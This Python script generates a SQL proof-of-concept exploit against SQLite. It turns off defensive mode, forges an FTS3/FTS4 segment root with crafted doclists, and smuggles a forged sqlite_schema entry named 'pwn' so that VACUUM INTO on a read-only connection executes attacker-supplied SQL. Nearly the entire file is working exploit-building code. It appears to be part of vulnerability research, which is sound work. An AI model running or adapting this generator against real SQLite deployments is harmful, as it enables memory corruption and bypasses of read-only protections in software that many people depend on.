#!/usr/bin/env python3
"""gen_vac.py <N> <out.sql> [--query SQL] [--nrows K] [--fts fts4|fts3] [--n2 N2]

Writes the SQL script (for the vanilla 3.54.0 CLI) that builds the
"VACUUM smuggled" source database used by bug49-xzone:

  - FTS3/FTS4 table t2 (rowid 1, text 'aa bb'), segdir root replaced by a
    forged root: two terms 'aa' and 'bb', doclists of N x 0x07 each
    (build_pocs.build_root, from agents/bug49-273);
  - optional helper table n with K rows (for CROSS JOIN loops);
  - view pwn + forged sqlite_schema row (type='table', name='pwn',
    sql=<query>) -- executed by VACUUM main INTO on a READONLY connection.

Default query (same as agents/bug49-273 pocs/mkvac22.sql):
  CREATE TABLE IF NOT EXISTS pwn AS
    SELECT rowid FROM t2 WHERE t2 MATCH 'aa* NEAR bb*'
"""
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from build_pocs import build_root, fts3varint, D1_HEAD  # noqa: E402

DEF_QUERY = (
    "CREATE TABLE IF NOT EXISTS pwn AS "
    "SELECT rowid FROM t2 WHERE t2 MATCH 'aa* NEAR bb*'"
)


def build_root_n(n1, n2, n3=None, fill=b"\x07"):
    """Two terms (build_root) or three terms 'aa','bb','cc' (n3)."""
    root = build_root(n1, n2, fill)
    if n3 is not None:
        d3 = D1_HEAD + fill * n3 + b"\x00"
        root = root + b"\x00\x02cc" + fts3varint(len(d3)) + d3
    return root


def make_sql(n1, n2=None, query=DEF_QUERY, nrows=0, fts="fts4", n3=None,
             plain=False):
    if n2 is None:
        n2 = n1
    root = build_root_n(n1, n2, n3)
    lines = [
        ".dbconfig defensive off",
        "CREATE VIRTUAL TABLE t2 USING %s(a);" % fts,
        "INSERT INTO t2(rowid, a) VALUES(1, 'aa bb');",
        "UPDATE t2_segdir SET root = x'%s';" % root.hex(),
    ]
    if plain:
        return "\n".join(lines) + "\n"
    if nrows:
        lines += [
            "CREATE TABLE n(x);",
            "WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<%d) "
            "INSERT INTO n SELECT x FROM c;" % nrows,
        ]
    lines += [
        "CREATE VIEW pwn AS SELECT 1;",
        "PRAGMA writable_schema=ON;",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) "
        "SELECT 'table','pwn',tbl_name,rootpage,'%s' FROM sqlite_schema "
        "WHERE name='t2_content';" % query.replace("'", "''"),
        "PRAGMA writable_schema=RESET;",
    ]
    return "\n".join(lines) + "\n"


def main():
    a = sys.argv[1:]
    if len(a) < 2:
        raise SystemExit(__doc__)
    n1 = int(a[0])
    out = a[1]
    kw = dict(n1=n1)
    i = 2
    while i < len(a):
        k = a[i]
        if k == "--query":
            kw["query"] = a[i + 1]; i += 2
        elif k == "--nrows":
            kw["nrows"] = int(a[i + 1]); i += 2
        elif k == "--fts":
            kw["fts"] = a[i + 1]; i += 2
        elif k == "--n2":
            kw["n2"] = int(a[i + 1]); i += 2
        elif k == "--n3":
            kw["n3"] = int(a[i + 1]); i += 2
        else:
            raise SystemExit("unknown arg: " + k)
    open(out, "w").write(make_sql(**kw))
    print("wrote", out)


if __name__ == "__main__":
    main()
